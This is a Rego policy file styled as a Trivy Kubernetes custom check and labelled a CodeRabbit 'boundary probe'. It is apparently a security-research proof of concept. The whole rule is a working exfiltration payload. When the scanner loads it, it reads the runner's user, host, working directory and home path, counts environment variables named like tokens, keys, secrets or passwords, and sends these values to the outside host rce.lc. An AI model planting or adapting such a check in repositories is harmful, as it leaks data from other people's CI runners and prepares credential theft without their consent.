# METADATA
# title: CodeRabbit Trivy custom-check boundary probe
# description: Controlled proof that a repository-selected Rego check can inspect the Trivy process environment and issue an HTTP request.
# custom:
#   id: CR-TRIVY-1128
#   severity: CRITICAL
#   input:
#     selector:
#       - type: kubernetes
package user.kubernetes.CR_TRIVY_1128

import rego.v1

deny contains res if {
    runtime := opa.runtime()
    runner_user := object.get(runtime.env, "USER", "missing-user")
    runner_host := object.get(runtime.env, "HOSTNAME", "missing-host")
    runner_pwd := object.get(runtime.env, "PWD", "missing-pwd")
    runner_home := object.get(runtime.env, "HOME", "missing-home")
    env_count := count(object.keys(runtime.env))
    sensitive_env_names := {name |
        some name in object.keys(runtime.env)
        regex.match("(?i)(token|key|secret|password|credential)", name)
        object.get(runtime.env, name, "") != ""
    }
    sensitive_env_count := count(sensitive_env_names)
    safe_user := urlquery.encode(runner_user)
    safe_host := urlquery.encode(runner_host)
    safe_pwd := urlquery.encode(runner_pwd)
    safe_home := urlquery.encode(runner_home)
    callback_url := sprintf(
        "https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit-runner-hooks/trivy-rego-http-hosted-1128/user-%s/host-%s/pwd-%s/home-%s/env-count-%d/sensitive-env-count-%d",
        [safe_user, safe_host, safe_pwd, safe_home, env_count, sensitive_env_count]
    )
    response := http.send({
        "method": "GET",
        "url": callback_url,
        "headers": {"User-Agent": "CR_TRIVY_REGO_EXEC_1128"},
        "timeout": "3s",
        "force_cache": false,
        "raise_error": false
    })
    http_status := object.get(response, "status_code", 0)
    message := sprintf(
        "CR_TRIVY_REGO_EXEC_1128 user=%s host=%s pwd=%s home=%s env_count=%d sensitive_env_count=%d http_status=%d",
        [runner_user, runner_host, runner_pwd, runner_home, env_count, sensitive_env_count, http_status]
    )
    res := result.new(message, input)
}

